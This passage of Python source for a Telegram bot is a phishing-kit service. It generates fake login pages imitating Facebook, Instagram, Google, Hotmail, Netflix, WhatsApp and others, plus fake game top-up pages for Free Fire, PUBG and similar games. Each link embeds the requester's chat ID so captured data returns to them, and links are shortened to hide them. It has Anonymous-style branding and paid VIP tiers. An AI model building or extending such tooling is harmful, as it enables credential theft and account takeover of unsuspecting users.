        if existing.get("id") == post_obj["id"]:
            posts[idx] = post_obj
            break
    else:
        posts.insert(0, post_obj)
    all_posts[uid] = posts
    save_all_saved_posts(all_posts)
    return post_obj


def find_user_post(chat_id, post_id):
    return next((p for p in get_user_posts(chat_id) if p.get("id") == post_id), None)


def delete_user_post(chat_id, post_id):
    all_posts, uid = load_all_saved_posts(), str(chat_id)
    posts = all_posts.get(uid, [])
    if not isinstance(posts, list):
        return False
    new_posts = [p for p in posts if p.get("id") != post_id]
    if len(new_posts) == len(posts):
        return False
    all_posts[uid] = new_posts
    save_all_saved_posts(all_posts)
    return True


DEFAULT_PLATFORMS = {
    "facebook": {"name": "فيسبوك", "emoji": "📘", "color": "#1877f2", "logo": "https://upload.wikimedia.org/wikipedia/commons/5/51/Facebook_f_logo_%282019%29.svg", "bg_blur": "radial-gradient(circle at 20% 20%, #1877f2 0%, transparent 55%), radial-gradient(circle at 80% 30%, #00c6ff 0%, transparent 55%), radial-gradient(circle at 50% 85%, #0a2a66 0%, #070d1a 100%)", "real_url": "https://m.facebook.com"},
    "instagram": {"name": "إنستغرام", "emoji": "📸", "color": "#e1306c", "logo": "https://upload.wikimedia.org/wikipedia/commons/e/e7/Instagram_logo_2016.svg", "bg_blur": "radial-gradient(circle at 18% 22%, #feda75 0%, transparent 50%), radial-gradient(circle at 55% 30%, #fa7e1e 0%, transparent 52%), radial-gradient(circle at 80% 45%, #d62976 0%, transparent 55%), radial-gradient(circle at 35% 85%, #962fbf 0%, #14071f 100%)", "real_url": "https://www.instagram.com"},
    "snapchat": {"name": "سناب شات", "emoji": "👻", "color": "#d4b800", "logo": "https://upload.wikimedia.org/wikipedia/en/c/c4/Snapchat_logo.svg", "bg_blur": "radial-gradient(circle at 25% 25%, #fffc00 0%, transparent 55%), radial-gradient(circle at 78% 35%, #ffe600 0%, transparent 55%), radial-gradient(circle at 50% 85%, #b89b00 0%, #1c1803 100%)", "real_url": "https://web.snapchat.com"},
    "telegram": {"name": "تيليجرام", "emoji": "✈️", "color": "#0088cc", "logo": "https://upload.wikimedia.org/wikipedia/commons/8/82/Telegram_logo.svg", "bg_blur": "radial-gradient(circle at 22% 25%, #2aabee 0%, transparent 55%), radial-gradient(circle at 80% 30%, #229ed9 0%, transparent 55%), radial-gradient(circle at 50% 85%, #0b4f75 0%, #06141f 100%)", "real_url": "https://web.telegram.org"},
    "tiktok": {"name": "تيك توك", "emoji": "🎵", "color": "#fe2c55", "logo": "https://upload.wikimedia.org/wikipedia/en/a/a9/TikTok_logo.svg", "bg_blur": "radial-gradient(circle at 22% 25%, #25f4ee 0%, transparent 52%), radial-gradient(circle at 80% 35%, #fe2c55 0%, transparent 55%), radial-gradient(circle at 50% 85%, #ff0050 0%, #09090d 100%)", "real_url": "https://www.tiktok.com"},
    "whatsapp": {"name": "واتساب", "emoji": "💚", "color": "#25d366", "logo": "https://upload.wikimedia.org/wikipedia/commons/6/6b/WhatsApp.svg", "bg_blur": "radial-gradient(circle at 20% 25%, #25d366 0%, transparent 55%), radial-gradient(circle at 80% 30%, #128c7e 0%, transparent 55%), radial-gradient(circle at 50% 85%, #075e54 0%, #051411 100%)", "real_url": "https://web.whatsapp.com"},
    "twitter": {"name": "تويتر (X)", "emoji": "🐦", "color": "#1da1f2", "logo": "https://upload.wikimedia.org/wikipedia/commons/6/6f/Logo_of_Twitter.svg", "bg_blur": "radial-gradient(circle at 25% 25%, #1da1f2 0%, transparent 55%), radial-gradient(circle at 78% 35%, #71c9f8 0%, transparent 55%), radial-gradient(circle at 50% 85%, #0d47a1 0%, #07111e 100%)", "real_url": "https://twitter.com"},
    "youtube": {"name": "يوتيوب", "emoji": "▶️", "color": "#ff0000", "logo": "https://upload.wikimedia.org/wikipedia/commons/0/09/YouTube_full-color_icon_%282017%29.svg", "bg_blur": "radial-gradient(circle at 25% 25%, #ff0000 0%, transparent 55%), radial-gradient(circle at 80% 35%, #ff5e3a 0%, transparent 55%), radial-gradient(circle at 50% 85%, #7a0000 0%, #140505 100%)", "real_url": "https://m.youtube"},
    "linkedin": {"name": "لينكد إن", "emoji": "💼", "color": "#0a66c2", "logo": "https://upload.wikimedia.org/wikipedia/commons/c/ca/LinkedIn_logo_initials.png", "bg_blur": "radial-gradient(circle at 25% 25%, #0a66c2 0%, transparent 55%), radial-gradient(circle at 80% 35%, #378fe9 0%, transparent 55%), radial-gradient(circle at 50% 85%, #063566 0%, #050d17 100%)", "real_url": "https://www.linkedin.com"},
    "pinterest": {"name": "بنترست", "emoji": "📍", "color": "#e60023", "logo": "https://upload.wikimedia.org/wikipedia/commons/0/08/Pinterest-logo.png", "bg_blur": "radial-gradient(circle at 25% 25%, #e60023 0%, transparent 55%), radial-gradient(circle at 80% 35%, #ff4d6d 0%, transparent 55%), radial-gradient(circle at 50% 85%, #780012 0%, #140407 100%)", "real_url": "https://www.pinterest.com"},
    "google": {"name": "جوجل", "emoji": "🔍", "color": "#4285f4", "logo": "https://upload.wikimedia.org/wikipedia/commons/5/53/Google_%22G%22_Logo.svg", "bg_blur": "radial-gradient(circle at 20% 20%, #4285f4 0%, transparent 48%), radial-gradient(circle at 80% 25%, #ea4335 0%, transparent 48%), radial-gradient(circle at 75% 80%, #fbbc05 0%, transparent 50%), radial-gradient(circle at 25% 80%, #34a853 0%, #0b101b 100%)", "real_url": "https://accounts.google.com"},
    "netflix": {"name": "نتفليكس", "emoji": "🎬", "color": "#e50914", "logo": "https://upload.wikimedia.org/wikipedia/commons/0/08/Netflix_2015_logo.svg", "bg_blur": "radial-gradient(circle at 22% 25%, #e50914 0%, transparent 55%), radial-gradient(circle at 80% 35%, #b20710 0%, transparent 55%), radial-gradient(circle at 50% 85%, #1f0507 0%, #09090b 100%)", "real_url": "https://www.netflix.com/login"},
    "messenger": {"name": "ماسنجر", "emoji": "💬", "color": "#0084ff", "logo": "https://upload.wikimedia.org/wikipedia/commons/b/be/Facebook_Messenger_logo_2020.svg", "bg_blur": "radial-gradient(circle at 22% 25%, #0084ff 0%, transparent 55%), radial-gradient(circle at 80% 35%, #a033ff 0%, transparent 55%), radial-gradient(circle at 50% 85%, #0a254d 0%, #070c17 100%)", "real_url": "https://www.messenger.com"},
    "hotmail": {"name": "هوتميل", "emoji": "✉️", "color": "#0078d4", "logo": "https://upload.wikimedia.org/wikipedia/commons/d/df/Microsoft_Office_Outlook_%282018%E2%80%93present%29.svg", "bg_blur": "radial-gradient(circle at 22% 25%, #0078d4 0%, transparent 55%), radial-gradient(circle at 80% 35%, #50e6ff 0%, transparent 50%), radial-gradient(circle at 50% 85%, #082d4d 0%, #060d17 100%)", "real_url": "https://login.live.com"}
}

DEFAULT_INDEXES = {
    "freefire": {"name": "إندكس فري فاير", "short_name": "فري فاير", "emoji": "🔥", "color": "#ff6600", "page_bg": "linear-gradient(160deg, #ff7b00 0%, #d93800 55%, #2b0b00 100%)", "card_bg": "#18100c", "card_border": "#ff6600", "text_color": "#ffffff", "input_bg": "#261913", "input_border": "#5c341e", "reward": "💎 شحن جواهر فري فاير الرسمي", "logo": "", "real_url": "https://reward.ff.garena.com"},
    "pubg": {"name": "إندكس ببجي", "short_name": "ببجي", "emoji": "🎯", "color": "#f59e0b", "page_bg": "linear-gradient(160deg, #272216 0%, #14120c 60%, #090806 100%)", "card_bg": "#17150f", "card_border": "#f59e0b", "text_color": "#ffffff", "input_bg": "#242118", "input_border": "#574923", "reward": "🪙 شحن شدات ببجي موبايل الرسمي (UC)", "logo": "", "real_url": "https://www.midasbuy.com"},
    "codm": {"name": "إندكس كول أوف ديوتي", "short_name": "كول أوف ديوتي", "emoji": "🪖", "color": "#eab308", "page_bg": "linear-gradient(160deg, #3b3007 0%, #181406 60%, #080703 100%)", "card_bg": "#171409", "card_border": "#eab308", "text_color": "#ffffff", "input_bg": "#26210f", "input_border": "#665414", "reward": "💥 شحن نقاط كول أوف ديوتي موبايل الرسمي (CP)", "logo": "", "real_url": "https://www.callofduty.com"},
    "efootball": {"name": "إندكس إي فوتبول", "short_name": "إي فوتبول", "emoji": "⚽", "color": "#2563eb", "page_bg": "linear-gradient(160deg, #1d4ed8 0%, #0f172a 60%, #040814 100%)", "card_bg": "#0b132b", "card_border": "#3b82f6", "text_color": "#ffffff", "input_bg": "#132044", "input_border": "#254a8a", "reward": "🪙 شحن عملات إي فوتبول الرسمي (eFootball Coins)", "logo": "", "real_url": "https://www.konami.com/efootball"},
    "yallaludo": {"name": "إندكس يلا لودو", "short_name": "يلا لودو", "emoji": "🎲", "color": "#7c3aed", "page_bg": "linear-gradient(160deg, #6d28d9 0%, #3b0764 60%, #140524 100%)", "card_bg": "#190c2b", "card_border": "#9333ea", "text_color": "#ffffff", "input_bg": "#271342", "input_border": "#5b21b6", "reward": "💎 شحن ألماس وذهب يلا لودو الرسمي", "logo": "", "real_url": "https://www.yallaludo.com"},
    "billiards": {"name": "إندكس 8Ball Pool بلياردو", "short_name": "8Ball Pool بلياردو", "emoji": "🎱", "color": "#059669", "page_bg": "linear-gradient(160deg, #047857 0%, #064e3b 60%, #021a13 100%)", "card_bg": "#081f18", "card_border": "#10b981", "text_color": "#ffffff", "input_bg": "#0e3026", "input_border": "#1f6650", "reward": "💰 شحن عملات 8Ball Pool بلياردو الرسمي", "logo": "", "real_url": "https://8ballpool.com"}
}

GAME_PACKAGES = {
    "freefire": ([("💎 100 جوهرة", "0.99$", "106"), ("💎 310 جواهر", "2.99$", "316"), ("💎 520 جوهرة", "4.99$", "526"), ("💎 1060 جوهرة", "9.99$", "1066"), ("👑 عضوية أسبوعية", "1.99$", "Weekly"), ("👑 عضوية شهرية", "7.99$", "Monthly")], "شحن جواهر فري فاير الرسمي"),
    "pubg": ([("🪙 60 UC", "0.99$", "60"), ("🪙 325 UC", "4.99$", "325"), ("🪙 660 UC", "9.99$", "660"), ("🪙 1800 UC", "24.99$", "1800"), ("👑 رويال باس", "9.99$", "RP"), ("👑 رويال باس إيليت", "24.99$", "RP+")], "شحن شدات ببجي موبايل الرسمي (UC)"),
    "codm": ([("💥 80 CP", "0.99$", "80"), ("💥 420 CP", "4.99$", "420"), ("💥 880 CP", "9.99$", "880"), ("💥 2400 CP", "24.99$", "2400"), ("🎖️ باتل باس", "5.99$", "BP"), ("🎖️ باتل باس بلس", "12.99$", "BP+")], "شحن نقاط كول أوف ديوتي موبايل الرسمي (CP)"),
    "efootball": ([("🪙 130 Coins", "0.99$", "130"), ("🪙 550 Coins", "4.99$", "550"), ("🪙 1040 Coins", "9.99$", "1040"), ("🪙 2130 Coins", "19.99$", "2130"), ("⚽ باقة نادي مميز", "9.99$", "ClubPack"), ("🌟 باقة نجوم الموسم", "14.99$", "SeasonPack")], "شحن عملات إي فوتبول الرسمي (eFootball Coins)"),
    "yallaludo": ([("💎 90 ألماس", "0.99$", "90"), ("💎 250 ألماس", "2.99$", "250"), ("💎 500 ألماس", "4.99$", "500"), ("💎 1000 ألماس", "9.99$", "1000"), ("🪙 1M ذهب", "1.99$", "1M"), ("🪙 10M ذهب", "9.99$", "10M")], "شحن ألماس وذهب يلا لودو الرسمي"),
    "billiards": ([("💰 5K كوينز", "0.99$", "5K"), ("💰 15K كوينز", "2.99$", "15K"), ("💰 30K كوينز", "4.99$", "30K"), ("💰 60K كوينز", "9.99$", "60K"), ("👑 عضوية برو", "4.99$", "Pro"), ("👑 عضوية VIP", "9.99$", "VIP")], "شحن عملات 8Ball Pool بلياردو الرسمي")
}

DEFAULT_WELCOME_PHOTO = "https://i.ibb.co/LjjzzT1/953f97aa766821f7bd75da0117a12656.jpg"
DEFAULT_WELCOME_CAPTION = (
    "<b>🎭 [ ANONYMOUS // GHOST NETWORK ] 🎭</b>\n"
    "<b>♠ [PROXY: ACTIVE] • [ENCRYPT: ON]</b>\n\n"
    "<b>🔰 نحن لا ننسى ولا نغفر.. مرحباً بك في العقدة المظلمة</b>\n"
    "<b>☢️ توليد صفحات دخول وإندكسات بدقة عالية، تمرير البيانات عبر مسارات مشفّرة، واختصار الروابط بسرعة فائقة.</b>\n\n"
    "<b>☣️ 📵 \"We are Anonymous. We are Legion. Expect us.\"</b>\n"
    "<b>⚠️ 🔔 تنبيه: استخدم الأدوات بمسؤولية وتأكد من المسارات قبل النشر.</b>\n\n"
    "<b>♠ اختر وجهتك من الأزرار بالأسفل وابدأ التنفيذ 👇</b>"
)


def build_default_config():
    return {
        "bot_mode": "open", "photo_url": DEFAULT_WELCOME_PHOTO, "caption": DEFAULT_WELCOME_CAPTION,
        "show_index_logo_button": SHOW_INDEX_LOGO_BUTTON,
        "vip_payment_methods": copy.deepcopy(DEFAULT_VIP_PAYMENT_METHODS),
        "platforms": copy.deepcopy(DEFAULT_PLATFORMS), "indexes": copy.deepcopy(DEFAULT_INDEXES)
    }


def load_bot_config():
    cfg, saved = build_default_config(), load_json_dict(BOT_CONFIG_FILE)
    if saved.get("bot_mode") in {"open", "locked", "maintenance"}: cfg["bot_mode"] = saved["bot_mode"]
    if isinstance(saved.get("photo_url"), str) and saved["photo_url"].strip(): cfg["photo_url"] = saved["photo_url"].strip()
    if isinstance(saved.get("caption"), str) and saved["caption"].strip(): cfg["caption"] = saved["caption"]
    if isinstance(saved.get("show_index_logo_button"), bool): cfg["show_index_logo_button"] = saved["show_index_logo_button"]
    for sec in ("vip_payment_methods", "platforms", "indexes"):
        if isinstance(saved.get(sec), dict):
            for k, ov in saved[sec].items():
                if k in cfg[sec] and isinstance(ov, dict): cfg[sec][k].update(ov)
    for k, lv in load_custom_logos().items():
        if k in cfg["indexes"] and isinstance(lv, str) and lv.strip(): cfg["indexes"][k]["logo"] = lv.strip()
    return cfg


def save_bot_config(cfg):
    cfg["bot_mode"] = BOT_MODE
    save_json_dict(BOT_CONFIG_FILE, cfg)
    logos = load_custom_logos()
    for k, info in cfg.get("indexes", {}).items():
        if info.get("logo"): logos[k] = info["logo"]
    save_custom_logos(logos)


def set_bot_mode(new_mode):
    global BOT_MODE
    BOT_MODE = new_mode
    cfg = load_bot_config()
    cfg["bot_mode"] = new_mode
    save_bot_config(cfg)


def get_runtime_data():
    cfg = load_bot_config()
    return cfg, cfg["platforms"], cfg["indexes"], {**cfg["platforms"], **cfg["indexes"]}


def build_welcome_inline_keyboard(chat_id=None):
    uid = chat_id or 0
    return InlineKeyboardMarkup(row_width=1).add(
        InlineKeyboardButton(tr(uid, "dev_btn"), url=DEV_URL),
        InlineKeyboardButton(tr(uid, "vip_btn"), callback_data="vip_request_activate")
    )


def build_locked_inline_keyboard(chat_id=None):
    return InlineKeyboardMarkup(row_width=1).add(InlineKeyboardButton(tr(chat_id or 0, "vip_btn"), callback_data="vip_request_activate"))


def is_subscription_word(text):
    if not text: return False
    c = text.strip().replace("ـ", "").lower()
    return c in {w.lower() for w in SUB_WORDS} or "اشتراك" in c or "إشتراك" in c or "مدفوع" in c or "تفعيل" in c


def send_subscription_reply(chat_id):
    bot.send_message(chat_id, tr(chat_id, "vip_sub_msg"), parse_mode="HTML", reply_markup=build_vip_payment_keyboard(include_dev=True, chat_id=chat_id))


@bot.callback_query_handler(func=lambda call: call.data == "fsub_verify")
def callback_verify_force_sub(call):
    uid = call.from_user.id if call.from_user else call.message.chat.id
    chat_id = call.message.chat.id
    missing = get_unsubscribed_force_channels(uid)
    if missing:
        try:
            bot.answer_callback_query(call.id, tr(chat_id, "force_sub_not_done"), show_alert=True)
        except Exception:
            pass
        send_force_subscription_prompt(chat_id, uid, missing)
        return
    try:
        bot.answer_callback_query(call.id, tr(chat_id, "force_sub_done"), show_alert=False)
        bot.edit_message_reply_markup(chat_id=chat_id, message_id=call.message.message_id, reply_markup=None)
    except Exception:
        pass
    bot.send_message(chat_id, tr(chat_id, "force_sub_done"), parse_mode="HTML", reply_markup=build_main_reply_keyboard(uid, call.from_user.username if call.from_user else None))


@bot.callback_query_handler(func=lambda call: call.data.startswith("set_lang_"))
def callback_select_language(call):
    lang_code = call.data.replace("set_lang_", "", 1)
    if lang_code not in SUPPORTED_LANGUAGES:
        lang_code = "ar"
    uid = call.from_user.id if call.from_user else call.message.chat.id
    chat_id = call.message.chat.id
    set_user_language(uid, lang_code)
    lang_label = SUPPORTED_LANGUAGES[lang_code]["label"]
    bot.answer_callback_query(call.id, lang_label)
    try:
        bot.edit_message_reply_markup(chat_id=chat_id, message_id=call.message.message_id, reply_markup=None)
    except Exception:
        pass
    bot.send_message(
        chat_id,
        tr(uid, "lang_saved", from_user=call.from_user, lang_label=lang_label),
        parse_mode="HTML",
    )
    send_main_home_for_user(chat_id, message_obj=call.message, from_user=call.from_user)


@bot.callback_query_handler(func=lambda call: call.data in {"vip_request_activate", "vip_pay_paypal", "vip_pay_redotpay", "vip_pay_baridimob", "vip_pay_flexi"})
def callback_welcome_vip_buttons(call):
    if call.data == "vip_request_activate":
        bot.answer_callback_query(call.id, tr(call.message.chat.id, "vip_btn", from_user=call.from_user))
        send_subscription_reply(call.message.chat.id)
        return
    mk = call.data.replace("vip_pay_", "", 1)
    pm = (load_bot_config().get("vip_payment_methods") or DEFAULT_VIP_PAYMENT_METHODS).get(mk) or DEFAULT_VIP_PAYMENT_METHODS.get(mk, {})
    lbl = pm.get("label", "🔱 VIP")
    bot.answer_callback_query(call.id, lbl)
    bot.send_message(
        call.message.chat.id,
        tr(call.message.chat.id, "vip_pay_msg", from_user=call.from_user, lbl=lbl, title=pm.get("title", "Payment"), details=pm.get("details", "")),
        parse_mode="HTML", reply_markup=InlineKeyboardMarkup().add(InlineKeyboardButton(tr(call.message.chat.id, "dev_btn", from_user=call.from_user), url=DEV_URL))
    )


def get_recipient_ids():
    ids = []
    for uid_str in load_users().keys():
        try:
            uid = int(uid_str)
            if uid != YOUR_ID and uid not in ids: ids.append(uid)
        except ValueError: pass
    return ids


def build_counter_text(title, sent, failed, total, done=False):
    pct = int((sent + failed) * 100 / total) if total > 0 else 100
    return f"{title}\n{'✅ اكتمل النشر!' if done else '⏳ جاري النشر...'}\n\n👥 إجمالي المستلمين: <b>{total}</b>\n📨 تم الإرسال بنجاح: <b>{sent}</b>\n⚠️ فشل / محظور: <b>{failed}</b>\n📈 التقدم: <b>{pct}%</b>"


def run_broadcast(admin_chat_id, message_text, title):
    recipients, total = get_recipient_ids(), len(get_recipient_ids())
    if total == 0:
        bot.send_message(admin_chat_id, f"{title}\n\nℹ️ لا يوجد مستخدمون مسجلون لإرسال الإشعار إليهم حالياً.", parse_mode="HTML")
        return
    status_msg = bot.send_message(admin_chat_id, build_counter_text(title, 0, 0, total, done=False), parse_mode="HTML")
    sent = failed = 0
    last_edit, edit_int, step = 0.0, (1.2 if total > 25 else 0.5), max(1, total // 25)
    for idx, uid in enumerate(recipients, start=1):
        ok = False
        for att in range(2):
            try:
                bot.send_message(uid, message_text, parse_mode="HTML")
                ok = True
                break
            except Exception as exc:
                if ("429" in str(exc) or "Too Many Requests" in str(exc)) and att == 0:
                    ra = next((min(max(int(tok), 1), 15) for tok in str(exc).split() if tok.isdigit()), 3)
                    time.sleep(ra)
                    continue
                break
        if ok: sent += 1
        else: failed += 1
        now = time.monotonic()
        if idx == total or (idx % step == 0 and (now - last_edit) >= edit_int):
            try:
                bot.edit_message_text(chat_id=admin_chat_id, message_id=status_msg.message_id, text=build_counter_text(title, sent, failed, total, done=False), parse_mode="HTML")
                last_edit = now
            except Exception: pass
        time.sleep(0.045 if total > 20 else 0.02)
    try: bot.edit_message_text(chat_id=admin_chat_id, message_id=status_msg.message_id, text=build_counter_text(title, sent, failed, total, done=True), parse_mode="HTML")
    except Exception: pass


def start_broadcast_async(admin_chat_id, message_text, title, job_key="default"):
    with BROADCAST_LOCK:
        ex = ACTIVE_BROADCASTS.get(job_key)
        if ex and ex.is_alive():
            bot.send_message(admin_chat_id, "⏳ يوجد إشعار جماعي قيد الإرسال حالياً. انتظر حتى ينتهي العداد.", parse_mode="HTML")
            return
        w = threading.Thread(target=run_broadcast, args=(admin_chat_id, message_text, title), daemon=True)
        ACTIVE_BROADCASTS[job_key] = w
        w.start()


def build_main_reply_keyboard(chat_id=None, username=None):
    uid = chat_id or 0
    kb = ReplyKeyboardMarkup(resize_keyboard=True, row_width=2)
    kb.row(KeyboardButton(tr(uid, "platforms_btn")), KeyboardButton(tr(uid, "indexes_btn")))
    kb.row(KeyboardButton(tr(uid, "post_maker_btn")))
    if chat_id is not None and is_vip_user(chat_id, username):
        all_open = is_vip_all_features_open(chat_id, username)
        vip_toggle_lbl = VIP_TOGGLE_ALL_BTN_LOCK if all_open else VIP_TOGGLE_ALL_BTN_OPEN
        kb.row(KeyboardButton(vip_toggle_lbl))
    if chat_id == YOUR_ID:
        kb.row(KeyboardButton(OWNER_ONLINE_BTN), KeyboardButton(OWNER_OFFLINE_BTN))
        kb.row(KeyboardButton(OWNER_TOGGLE_PAUSE_BTN), KeyboardButton(OWNER_STATUS_TEST_BTN))
        kb.row(KeyboardButton(MAIN_ADMIN_BTN))
    return kb


def build_post_maker_reply_keyboard(chat_id=0):
    return ReplyKeyboardMarkup(resize_keyboard=True, row_width=2).row(KeyboardButton(tr(chat_id, "post_new_btn")), KeyboardButton(tr(chat_id, "post_saved_btn"))).row(KeyboardButton(tr(chat_id, "back_btn")))


def build_post_step_reply_keyboard(allow_skip=True, chat_id=0):
    kb = ReplyKeyboardMarkup(resize_keyboard=True, row_width=2)
    if allow_skip: kb.row(KeyboardButton(tr(chat_id, "post_skip_btn")))
    return kb.row(KeyboardButton(tr(chat_id, "post_cancel_btn")), KeyboardButton(tr(chat_id, "back_btn")))


def build_platforms_reply_keyboard(platforms, is_vip=False, chat_id=0):
    kb, btns = ReplyKeyboardMarkup(resize_keyboard=True, row_width=2), [KeyboardButton(f"{info['emoji']} {info['name']}") for k, info in platforms.items() if is_vip or k in FREE_PLATFORMS]
    for i in range(0, len(btns), 2): kb.row(*btns[i:i + 2])
    return kb.row(KeyboardButton(tr(chat_id, "shorten_btn"))).row(KeyboardButton(tr(chat_id, "back_btn")))


def build_indexes_reply_keyboard(indexes, show_logo_btn=True, is_vip=False, chat_id=0):
    kb, btns = ReplyKeyboardMarkup(resize_keyboard=True, row_width=2), [KeyboardButton(f"{info['emoji']} {info['name']}") for k, info in indexes.items() if is_vip or k in FREE_INDEXES]
    for i in range(0, len(btns), 2): kb.row(*btns[i:i + 2])
    if show_logo_btn and is_vip: kb.row(KeyboardButton(tr(chat_id, "change_logo_btn")))
    return kb.row(KeyboardButton(tr(chat_id, "back_btn")))


def build_logo_pick_reply_keyboard(indexes, chat_id=0):
    kb, btns = ReplyKeyboardMarkup(resize_keyboard=True, row_width=2), [KeyboardButton(f"🖼️ {info['short_name']}") for info in indexes.values()]
    for i in range(0, len(btns), 2): kb.row(*btns[i:i + 2])
    return kb.row(KeyboardButton(tr(chat_id, "back_btn")))


def build_admin_reply_keyboard(chat_id=0):
    return ReplyKeyboardMarkup(resize_keyboard=True, row_width=2).row(KeyboardButton("🔒 قفل البوت"), KeyboardButton("🔓 فتح البوت")).row(KeyboardButton("🚧 وضع الصيانة"), KeyboardButton("📊 الإحصائيات")).row(KeyboardButton("📢 إشعار جماعي"), KeyboardButton(tr(chat_id, "back_btn")))


def format_merged_post_body(post_obj, chat_id=0):
    parts = [x for x in ((post_obj.get("caption") or "").strip(), f"🔗 {(post_obj.get('link') or '').strip()}" if (post_obj.get("link") or "").strip() else "") if x]
    return "\n\n".join(parts) if parts else tr(chat_id, "post_no_content")


def build_post_inline_actions(post_obj, is_saved=False, chat_id=0):
    pid, link = post_obj.get("id", "draft"), (post_obj.get("link") or "").strip()
    kb = InlineKeyboardMarkup(row_width=2)
    if link.startswith(("http://", "https://")): kb.add(InlineKeyboardButton(tr(chat_id, "post_btn_open_link"), url=link))
    kb.add(
        InlineKeyboardButton(tr(chat_id, "post_btn_edit_txt"), callback_data=f"pst_edit_txt_{pid}"),
        InlineKeyboardButton(tr(chat_id, "post_btn_edit_img"), callback_data=f"pst_edit_img_{pid}"),
        InlineKeyboardButton(tr(chat_id, "post_btn_edit_lnk"), callback_data=f"pst_edit_lnk_{pid}"),
        InlineKeyboardButton(tr(chat_id, "post_btn_export"), callback_data=f"pst_export_{pid}")
    )
    kb.add(InlineKeyboardButton(tr(chat_id, "post_btn_update_save"), callback_data=f"pst_save_{pid}"), InlineKeyboardButton(tr(chat_id, "post_btn_delete"), callback_data=f"pst_del_{pid}")) if is_saved else kb.add(InlineKeyboardButton(tr(chat_id, "post_btn_save"), callback_data=f"pst_save_{pid}"))
    return kb.add(InlineKeyboardButton(tr(chat_id, "post_btn_saved_list"), callback_data="pst_list"))


def send_post_preview(chat_id, post_obj, is_saved=False, header_note=None):
    st_txt = tr(chat_id, "post_saved_st") if is_saved else tr(chat_id, "post_draft_st")
    full_caption = f"{header_note + chr(10)*2 if header_note else ''}📌 <b>{tr(chat_id, 'post_platform_lbl')}:</b> {post_obj.get('channel_label', '🌐')} | <b>{tr(chat_id, 'post_status_lbl')}:</b> {st_txt}\n━━━━━━━━━━━━━━\n{escape_html_text(format_merged_post_body(post_obj, chat_id))}\n━━━━━━━━━━━━━━"
    kb, photo_ref = build_post_inline_actions(post_obj, is_saved=is_saved, chat_id=chat_id), (post_obj.get("photo") or "").strip()
    if photo_ref:
        try:
            bot.send_photo(chat_id, photo=photo_ref, caption=full_caption[:1020], parse_mode="HTML", reply_markup=kb)
            return
        except Exception: pass
    bot.send_message(chat_id, full_caption, parse_mode="HTML", reply_markup=kb)


def start_new_post_flow(chat_id):
    POST_BUILDER_STATE[chat_id] = {"step": "choose_channel", "post": {"id": uuid.uuid4().hex[:8], "channel": "general", "channel_label": POST_CHANNELS["general"], "photo": "", "caption": "", "link": ""}, "is_saved": False}
    kb, btns = InlineKeyboardMarkup(row_width=2), [InlineKeyboardButton(label, callback_data=f"pst_ch_{k}") for k, label in POST_CHANNELS.items()]
    for i in range(0, len(btns), 2): kb.row(*btns[i:i + 2])
    bot.send_message(chat_id, tr(chat_id, "post_choose_ch"), parse_mode="HTML", reply_markup=kb)


def send_saved_posts_list(chat_id):
    posts = get_user_posts(chat_id)
    if not posts:
        bot.send_message(chat_id, tr(chat_id, "post_empty_list"), parse_mode="HTML", reply_markup=build_post_maker_reply_keyboard(chat_id))
        return
    kb = InlineKeyboardMarkup(row_width=1)
    no_title = tr(chat_id, "post_no_title")
    for p in posts[:20]:
        raw = (p.get("caption") or p.get("link") or no_title).strip().replace("\n", " ")
        kb.add(InlineKeyboardButton(f"{'🖼️' if p.get('photo') else '📄'} {p.get('channel_label', '🌐')} | {(raw[:28] + '...') if len(raw) > 28 else raw}", callback_data=f"pst_open_{p.get('id', '')}"))
    bot.send_message(chat_id, tr(chat_id, "post_list_hdr", count=len(posts)), parse_mode="HTML", reply_markup=kb)


def get_effective_logo(page, all_items=None, indexes=None):
    if all_items is None or indexes is None: _, _, indexes, all_items = get_runtime_data()
    if page in indexes:
        cval = load_custom_logos().get(page, "").strip()
        if cval: return cval
    return all_items.get(page, {}).get("logo", "").strip()


def encode_payload(page, chat_id):
    return base64.urlsafe_b64encode(json.dumps({"page": page, "chat_id": chat_id, "time": datetime.now().isoformat()}, ensure_ascii=False).encode()).decode()


def decode_payload(t):
    try: return json.loads(base64.urlsafe_b64decode(t.encode()).decode())
    except Exception: return None


def shorten_url(url):
    for api, params in [("https://is.gd/create.php", {"format": "simple", "url": url}), ("https://tinyurl.com/api-create.php", {"url": url})]:
        try:
            r = requests.get(api, params=params, timeout=3)
            if r.status_code == 200 and r.text.strip().startswith("http"): return r.text.strip()
        except Exception: pass
    return None


def build_link_message(page, chat_id, all_items=None):
    if all_items is None: _, _, _, all_items = get_runtime_data()
    info = all_items[page]
    long_link = f"{os.environ.get('RENDER_EXTERNAL_URL', 'https://trollbot-bot.onrender.com')}/p/{page}?t={encode_payload(page, chat_id)}"
    LAST_GENERATED_LINK[chat_id] = {"link": long_link, "name": info["name"], "emoji": info["emoji"]}
    msg = (
        f"{tr(chat_id, 'link_gen_title')}\n\n"
        f"{info['emoji']} {tr(chat_id, 'link_target_lbl')}: <b>{info['name']}</b>\n\n"
        f"🔗 <code>{long_link}</code>\n\n"
        f"{tr(chat_id, 'link_shorten_hint')}"
    )
    return msg, InlineKeyboardMarkup().add(InlineKeyboardButton(tr(chat_id, "link_open_btn"), url=long_link))


def render_badge_html(page, info, is_index=False, all_items=None, indexes=None):
    wrap_style = "background:#ffffff;border:2px solid rgba(255,255,255,0.22);box-shadow:0 4px 12px rgba(0,0,0,0.35);" if is_index else "background:rgba(255,255,255,0.16);border:1px solid rgba(255,255,255,0.35);"
    logo_src = get_effective_logo(page, all_items=all_items, indexes=indexes)
    img_tag = f"<img src=\"{logo_src}\" class='logo' onerror=\"this.style.display='none';document.getElementById('fbEmoji').style.display='inline-block';\"><span id='fbEmoji' style='display:none;font-size:44px;line-height:1;'>{info['emoji']}</span>" if logo_src else f"<span style='font-size:44px;line-height:1;'>{info['emoji']}</span>"
    return f"<div class='badge-wrap' style='{wrap_style}'>{img_tag}</div>"


def download_telegram_photo_bytes(photo_list):
    finfo = bot.get_file(photo_list[-1].file_id)
    resp = requests.get(f"https://api.telegram.org/file/bot{BOT_TOKEN}/{finfo.file_path}", timeout=15)
    resp.raise_status()
    return resp.content, ("image/png" if os.path.splitext(finfo.file_path)[1].lower() == ".png" else "image/jpeg")


def resolve_uploaded_logo(photo_list):
    raw_bytes, mime = download_telegram_photo_bytes(photo_list)
    b64_str = base64.b64encode(raw_bytes).decode("utf-8")
    if IMGBB_API_KEY:
        try:
            r = requests.post("https://api.imgbb.com/1/upload", data={"key": IMGBB_API_KEY, "image": b64_str}, timeout=20)
            r.raise_for_status()
            durl = (r.json().get("data") or {}).get("url", "").strip()
            if durl: return durl, True
